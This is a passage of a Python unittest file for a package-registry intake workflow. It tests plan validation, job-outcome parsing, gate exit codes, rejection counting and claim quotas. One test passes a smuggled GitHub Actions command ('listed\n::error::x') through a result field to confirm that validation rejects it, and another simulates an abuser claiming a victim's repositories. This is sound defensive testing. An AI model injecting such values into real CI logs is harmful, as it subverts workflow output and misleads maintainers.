        other = {**GOOD, "id": other_id, "short_id": short(other_id), "name": "pkg2",
                 "repository": "acme/pkg2"}
        # Distinct short ids pass; a shared one is refused by validation...
        intake.validate_plan({"candidates": [GOOD, other], "failures": [], "yanks": []})
        with self.assertRaises(intake.Fatal):
            intake.validate_plan({"candidates": [GOOD, {**other, "short_id": GOOD["short_id"]}],
                                  "failures": [], "yanks": []})
        # ...so discover-plan drops the later colliding candidate instead of failing the run.
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            state = d / "state"
            state.mkdir()
            cands = [{**GOOD, "created_at": UPDATED}, {**other, "created_at": UPDATED}]
            (state / "state.json").write_bytes(intake.canonical_json({"candidates": cands, "failures": [], "yanks": {}}))
            out_file = d / "out.txt"
            os.environ["GITHUB_OUTPUT"] = str(out_file)
            args = type("A", (), {"state": str(state), "out": str(d / "plan.json"), "trout": None})()
            real = intake.short_id
            try:
                intake.short_id = lambda cid: "0" * 16
                with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()) as err:
                    intake.cmd_discover_plan(args)
            finally:
                intake.short_id = real
                del os.environ["GITHUB_OUTPUT"]
            doc = json.loads((d / "plan.json").read_text())
            self.assertEqual([c["name"] for c in doc["candidates"]], ["pkg"])
            self.assertIn("short id", err.getvalue())

    def test_short_id_matches_the_apply_job(self):
        """apply recomputes the short id with `sha256sum | cut -c 1-16`."""
        text = WORKFLOW.read_text()
        self.assertIn("""printf '%s' "$id" | sha256sum | cut -c 1-16""", text)
        if shutil.which("sha256sum"):
            out = subprocess.run(["bash", "-c", """printf '%s' "$1" | sha256sum | cut -c 1-16""", "_", GOOD["id"]],
                                 capture_output=True, text=True, check=True).stdout.strip()
            self.assertEqual(out, intake.short_id(GOOD["id"]))
        self.assertIn("name: static ${{ matrix.short_id }}", text)
        self.assertIn("name: test ${{ matrix.short_id }}", text)
        self.assertNotIn("${{ matrix.id }}", text)

    def test_fetch_checks_the_record_digest(self):
        with tempfile.TemporaryDirectory() as d:
            with Patch(http_get=lambda url, limit, **kw: RECORD):
                with self.assertRaises(intake.Fatal) as ctx:
                    intake.fetch_release("acme/pkg", "v0.1.0", "pkg", "0.1.0", SHA, Path(d) / "c")
                self.assertIn("changed since discovery", str(ctx.exception))
                paths = intake.fetch_release("acme/pkg", "v0.1.0", "pkg", "0.1.0", DIGEST, Path(d) / "c2")
                self.assertEqual(sorted(paths), ["archive", "bundle", "record"])


WORKFLOW = Path(__file__).resolve().parent.parent / ".github" / "workflows" / "intake.yml"


def workflow_jq(start: str, end: str) -> str:
    text = WORKFLOW.read_text()
    i = text.index(start) + len(start)
    return text[i : text.index(end, i)]


@unittest.skipUnless(shutil.which("jq"), "jq is not installed")
class ApplyLegs(unittest.TestCase):
    """Runs the jq program of the apply job in intake.yml."""

    ID = short(f"pkg@0.1.0 acme/pkg {SHA}")

    def leg(self, jobs: list, name: str, step: str) -> str:
        program = workflow_jq("""jq -r --arg n "$1" --arg s "$2" '""", "' \"$work/jobs.json\"")
        out = subprocess.run(["jq", "-r", "--arg", "n", name, "--arg", "s", step, program],
                             input=json.dumps(jobs), capture_output=True, text=True, check=True)
        return out.stdout.strip()

    def job(self, conclusion, step_conclusion=None, kind="test", status="completed", undecided=None):
        step = "Run the test gate" if kind == "test" else "Run the static gate"
        steps = [{"name": "Download the release", "conclusion": "success"}]
        if step_conclusion:
            steps.append({"name": step, "conclusion": step_conclusion})
        if undecided:
            steps.append({"name": "Admission undecided", "conclusion": undecided})
        return {"name": f"{kind} {self.ID}", "status": status, "conclusion": conclusion, "steps": steps}

    def test_undecided_admission_is_an_error(self):
        """`trout registry admit` exit 3: the gate step succeeds and "Admission undecided"
        fails the job, which is an error (3-strike), never a rejection."""
        for kind, step in (("test", "Run the test gate"), ("static", "Run the static gate")):
            name = f"{kind} {self.ID}"
            self.assertEqual(self.leg([self.job("failure", "success", kind=kind, undecided="failure")], name, step),
                             "error")
            # Even if the gate step were also marked failed, an undecided admission is an error.
            self.assertEqual(self.leg([self.job("failure", "failure", kind=kind, undecided="failure")], name, step),
                             "error")
            # A skipped undecided step leaves a plain gate failure a rejection.
            self.assertEqual(self.leg([self.job("failure", "failure", kind=kind, undecided="skipped")], name, step),
                             "failed")

    def test_outcomes(self):
        t, s = f"test {self.ID}", "Run the test gate"
        self.assertEqual(self.leg([self.job("success")], t, s), "passed")
        self.assertEqual(self.leg([self.job("failure", "failure")], t, s), "failed")
        # Runner behavior: a job timeout-minutes expiry cancels the running step (the job
        # ends failed or cancelled), so a job timeout is an error, never a rejection. A
        # step-level timeout would end the step as failed and reject, which is why the gate
        # steps have none (checked below).
        self.assertEqual(self.leg([self.job("failure", "cancelled")], t, s), "error")
        self.assertEqual(self.leg([self.job("cancelled", "cancelled")], t, s), "error")
        self.assertEqual(self.leg([self.job("cancelled", "failure")], t, s), "error")
        self.assertEqual(self.leg([self.job("failure")], t, s), "error")
        self.assertEqual(self.leg([self.job("success", kind="static")], t, s), "error")
        self.assertEqual(self.leg([self.job("success"), self.job("success")], t, s), "error")
        self.assertEqual(self.leg([self.job("success", status="in_progress")], t, s), "error")
        self.assertEqual(self.leg([self.job("failure", "failure", kind="static")],
                                  f"static {self.ID}", "Run the static gate"), "failed")
        self.assertEqual(self.leg([self.job("failure", "cancelled", kind="static")],
                                  f"static {self.ID}", "Run the static gate"), "error")
        # The same name and version from another repository or other bytes is another leg.
        self.assertEqual(self.leg([self.job("success")], f"test {short(f'pkg@0.1.0 acme/other {SHA}')}", s),
                         "error")


def gate_script(step: str) -> str:
    """The `run:` script of a gate step in intake.yml, with the indentation removed."""
    text = WORKFLOW.read_text()
    i = text.index(f"- name: {step}")
    j = text.index("        run: |\n", i) + len("        run: |\n")
    lines = []
    for line in text[j:].split("\n"):
        if line.strip() and not line.startswith("          "):
            break
        lines.append(line[10:])
    return "\n".join(lines)


class GateSteps(unittest.TestCase):
    def test_admit_exit_codes(self):
        """0 passes, 1 fails the gate step (a rejection), anything else (3: could not
        decide, or a crash) passes the gate step and marks the leg undecided."""
        text = WORKFLOW.read_text()
        for step in ("Run the static gate", "Run the test gate"):
            script = gate_script(step)
            for status, exit_code, undecided in ((0, 0, ""), (1, 1, ""), (3, 0, "3"), (139, 0, "139")):
                with tempfile.TemporaryDirectory() as d:
                    d = Path(d)
                    (d / "bin").mkdir()
                    stub = d / "bin" / "trout"
                    stub.write_text(f"#!/bin/sh\necho verdict\nexit {status}\n")
                    stub.chmod(0o755)
                    out = d / "output"
                    out.write_text("")
                    env = {**os.environ, "PATH": f"{d / 'bin'}:{os.environ['PATH']}", "RUNNER_TEMP": str(d),
                           "GITHUB_OUTPUT": str(out), "TAG": "v0.1.0", "NAME": "pkg", "VERSION": "0.1.0"}
                    run = subprocess.run(["bash", "-eo", "pipefail", "-c", script], env=env,
                                         capture_output=True, text=True)
                    self.assertEqual(run.returncode, exit_code, (step, status, run.stdout, run.stderr))
                    outputs = dict(l.split("=", 1) for l in out.read_text().splitlines() if "=" in l)
                    self.assertEqual(outputs.get("undecided", ""), undecided, (step, status))
            # The undecided step follows the gate step and runs only when it set the output.
            i = text.index(f"- name: {step}")
            k = text.index("- name: Admission undecided", i)
            end = re.search(r"\n\n  \S", text[k:])
            block = text[i : k + end.start()] if end else text[i:]
            self.assertNotIn("\n      - name:", block.split("- name: Admission undecided")[1])
            self.assertIn("id: gate", block)
            self.assertIn("if: steps.gate.outputs.undecided != ''", block)
            self.assertIn("exit 1", block.split("- name: Admission undecided")[1])

    def test_gate_steps_have_no_step_timeout(self):
        text = WORKFLOW.read_text()
        for step in ("Run the static gate", "Run the test gate"):
            i = text.index(f"- name: {step}")
            j = text.find("\n      - name:", i + 1)
            block = text[i : j if j != -1 else len(text)]
            block = block[: block.find("\n    steps:") if "\n    steps:" in block else len(block)]
            self.assertNotIn("timeout-minutes", block.split("run: |")[0], step)


PAGES = WORKFLOW.with_name("pages.yml")


class Pages(unittest.TestCase):
    def test_concurrency_is_per_ref_and_deploy_is_main_only(self):
        text = PAGES.read_text()
        self.assertIn("  group: pages-${{ github.ref }}\n", text)
        deploy = text[text.index("\n  deploy:\n"):]
        self.assertIn("    if: github.ref == 'refs/heads/main'\n", deploy.split("    steps:")[0])

    def test_git_diff_errors_fail_the_freshness_check(self):
        text = PAGES.read_text()
        i = text.index("- name: Check that main has not moved")
        j = text.index("        run: |\n", i) + len("        run: |\n")
        lines = []
        for line in text[j:].split("\n"):
            if line.strip() and not line.startswith("          "):
                break
            lines.append(line[10:])
        script = "\n".join(lines)
        sha, head = "a" * 40, "b" * 40
        for moved, diff_status, exit_code, deploy in ((False, 0, 0, "true"), (True, 0, 0, "true"),
                                                      (True, 1, 0, "false"), (True, 128, 1, None)):
            with tempfile.TemporaryDirectory() as d:
                d = Path(d)
                (d / "bin").mkdir()
                git = d / "bin" / "git"
                git.write_text(
                    "#!/bin/sh\n"
                    f'case "$1" in fetch) exit 0;; rev-parse) echo {head if moved else sha};;'
                    f" diff) exit {diff_status};; *) exit 9;; esac\n")
                git.chmod(0o755)
                out = d / "output"
                out.write_text("")
                env = {**os.environ, "PATH": f"{d / 'bin'}:{os.environ['PATH']}", "SHA": sha,
                       "GITHUB_OUTPUT": str(out)}
                run = subprocess.run(["bash", "-eo", "pipefail", "-c", script], env=env,
                                     capture_output=True, text=True)
                self.assertEqual(run.returncode, exit_code, (moved, diff_status, run.stdout, run.stderr))
                outputs = dict(l.split("=", 1) for l in out.read_text().splitlines() if "=" in l)
                self.assertEqual(outputs.get("deploy"), deploy, (moved, diff_status))


class Report(unittest.TestCase):
    URL = "https://github.com/petal-labs/trout-index/actions/runs/1"

    def report(self, index: Path, results: list, failures: list = (), now: int = NOW) -> str:
        comment = index.parent / "comment.md"
        plan, digest = write_plan(index.parent, {"candidates": [], "failures": list(failures), "yanks": []})
        os.environ["RESULTS"] = json.dumps(results)
        os.environ.pop("GITHUB_OUTPUT", None)
        args = type("A", (), {"index": str(index), "run_url": self.URL, "comment": str(comment), "now": str(now),
                              "plan": plan, "plan_sha256": digest})()
        try:
            with redirect_stdout(io.StringIO()):
                intake.cmd_report(args)
        finally:
            del os.environ["RESULTS"]
        return comment.read_text()

    @staticmethod
    def result(name, outcome, sha=SHA, asset="RA_a@" + UPDATED):
        return {"kind": "release", "name": name, "version": "1.0.0", "tag": "v1.0.0", "repository": f"acme/{name}",
                "record_sha256": sha, "record_asset": asset, "outcome": outcome}

    def files(self, index: Path) -> list[str]:
        return sorted(p.relative_to(index / "rejections").as_posix() for p in (index / "rejections").rglob("*.json"))

    def test_stages_and_comment(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            body = self.report(index, [self.result("st", "rejected_static"), self.result("te", "rejected_test"),
                                       self.result("ok", "listed")])
            self.assertEqual(self.files(index), ["st/1.0.0.json", "te/1.0.0.json"])
            doc = json.loads((index / "rejections/st/1.0.0.json").read_text())
            self.assertEqual((doc["stage"], doc["record_asset"]), ("static", "RA_a@" + UPDATED))
            self.assertEqual(json.loads((index / "rejections/te/1.0.0.json").read_text())["stage"], "test")
            self.assertIn("@acme", body)
            self.assertNotIn("acme/ok", body)

    def test_repeated_errors_become_a_rejection(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            for _ in range(intake.MAX_ERRORS - 1):
                self.assertEqual(self.report(index, [self.result("tmp", "error")]), "")
            self.assertEqual(self.files(index), ["tmp/1.0.0.errors.json"])
            # A replaced asset starts counting again.
            new = "RA_b@" + UPDATED
            self.report(index, [self.result("tmp", "error", asset=new)])
            doc = json.loads((index / "rejections/tmp/1.0.0.errors.json").read_text())
            self.assertEqual(doc, {"errors": 1, "key": new})
            for _ in range(intake.MAX_ERRORS - 1):
                self.report(index, [self.result("tmp", "error", asset=new)])
            self.assertEqual(self.files(index), ["tmp/1.0.0.json"])
            doc = json.loads((index / "rejections/tmp/1.0.0.json").read_text())
            self.assertEqual((doc["stage"], doc["record_asset"]), ("errors", new))
            # A listing clears the error count.
            self.report(index, [self.result("tmp2", "error")])
            self.report(index, [self.result("tmp2", "listed")])
            self.assertNotIn("tmp2/1.0.0.errors.json", self.files(index))

    def test_download_failures_count_as_errors(self):
        failure = {"name": "dl", "version": "1.0.0", "tag": "v1.0.0", "repository": "acme/dl",
                   "record_asset": "RA_d@" + UPDATED}
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            # A 45-minute outage spans at most two UTC hours: never three errors.
            for minute in range(0, 50, 5):
                self.assertEqual(self.report(index, [], [failure], now=NOW + 30 * 60 + minute * 60), "")
            doc = json.loads((index / "rejections/dl/1.0.0.errors.json").read_text())
            self.assertEqual(doc["errors"], 2)
            self.assertFalse((index / "rejections/dl/1.0.0.json").exists())
            # Failures in a third distinct hour reject it.
            body = self.report(index, [], [failure], now=NOW + 3 * 3600)
            doc = json.loads((index / "rejections/dl/1.0.0.json").read_text())
            self.assertEqual((doc["stage"], doc["record_sha256"], doc["record_asset"]),
                             ("errors", None, failure["record_asset"]))
            self.assertIn("not downloadable", body)
            # Discover now skips it without a download.
            self.assertTrue(intake.already_rejected(index, "dl", "1.0.0", asset=failure["record_asset"]))

    def test_other_errors_are_not_rate_limited_by_hour(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            for _ in range(intake.MAX_ERRORS):
                self.report(index, [Report.result("tmp", "error")])
            self.assertTrue((index / "rejections/tmp/1.0.0.json").exists())

    def test_yank_errors_stop_after_three(self):
        def yanks(outcome, key=SHA):
            return [{"kind": "yanks", "name": "pkg", "key": key, "outcome": "applied"},
                    {"kind": "yanks", "name": "pkg", "key": key, "outcome": outcome}]

        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            for _ in range(intake.MAX_ERRORS - 1):
                self.assertEqual(self.report(index, yanks("error")), "")
            self.assertIsNone(intake.blocked_yanks(index, "pkg"))
            body = self.report(index, yanks("error"))
            self.assertIn("refused 3 times", body)
            self.assertEqual(intake.blocked_yanks(index, "pkg"), SHA)
            self.report(index, yanks("applied", key="b" * 64))
            self.assertEqual(self.files(index), [])

    def test_rejects_bad_results_and_plans(self):
        with self.assertRaises(intake.Fatal):
            intake.validate_results([{**self.result("pkg", "listed"), "outcome": "listed\n::error::x"}])
        with self.assertRaises(intake.Fatal):
            intake.validate_results([{**self.result("pkg", "listed"), "label": "c0"}])
        with self.assertRaises(intake.Fatal):
            intake.validate_results([{"kind": "yanks", "name": "pkg", "key": SHA, "outcome": "listed"}])
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            plan, _ = write_plan(Path(d), {"candidates": [], "failures": [], "yanks": []})
            args = type("A", (), {"index": str(index), "run_url": self.URL, "comment": str(Path(d) / "c.md"),
                                  "now": str(NOW), "plan": plan, "plan_sha256": SHA})()
            with self.assertRaises(intake.Fatal):
                intake.cmd_report(args)


class PendingClaims(unittest.TestCase):
    def run_cmd(self, func, **kw) -> str:
        out = io.StringIO()
        with redirect_stdout(out), redirect_stderr(io.StringIO()):
            func(type("A", (), kw)())
        return out.getvalue().strip()

    def test_quota_counts_the_issue_author_not_the_repository_owner(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d))
            regs = index / "registrations"
            # Mallory (id 666) claims three names for the victim's repositories.
            for n in ("a", "b", "c"):
                (regs / f"{n}.json").write_bytes(registration(n, repo="victim/x"))
                self.run_cmd(intake.cmd_record_author, index=str(index), name=n, author_id="666")
            self.assertEqual(self.run_cmd(intake.cmd_pending_claims, index=str(index), author_id="666"), "3")
            # The victim (id 42) still has a full quota.
            self.assertEqual(self.run_cmd(intake.cmd_pending_claims, index=str(index), author_id="42"), "0")
            # Listed or expired claims stop counting and are pruned.
            (regs / "a.json").unlink()
            self.assertEqual(self.run_cmd(intake.cmd_pending_claims, index=str(index), author_id="666"), "2")
            self.run_cmd(intake.cmd_prune_authors, index=str(index))
            self.assertEqual(json.loads((regs / ".authors").read_text()), {"b": 666, "c": 666})
            self.assertTrue((regs / ".authors").read_bytes().endswith(b"}\n"))

    def test_rejects_bad_input(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d))
            for bad in ("0", "-1", "1e3", "", "12 3"):
                with self.assertRaises(intake.Fatal):
                    self.run_cmd(intake.cmd_pending_claims, index=str(index), author_id=bad)
            with self.assertRaises(intake.Fatal):
                self.run_cmd(intake.cmd_record_author, index=str(index), name="missing", author_id="1")
            (index / "registrations" / ".authors").write_text('{"a": "x"}')
            with self.assertRaises(intake.Fatal):
                self.run_cmd(intake.cmd_pending_claims, index=str(index), author_id="1")

    def test_trout_ignores_the_sidecar_name(self):
        # trout reads every registrations/*.json as a claim; the sidecar must not match.
        self.assertFalse(intake.AUTHORS_FILE.endswith(".json"))


if __name__ == "__main__":
    unittest.main(verbosity=1)
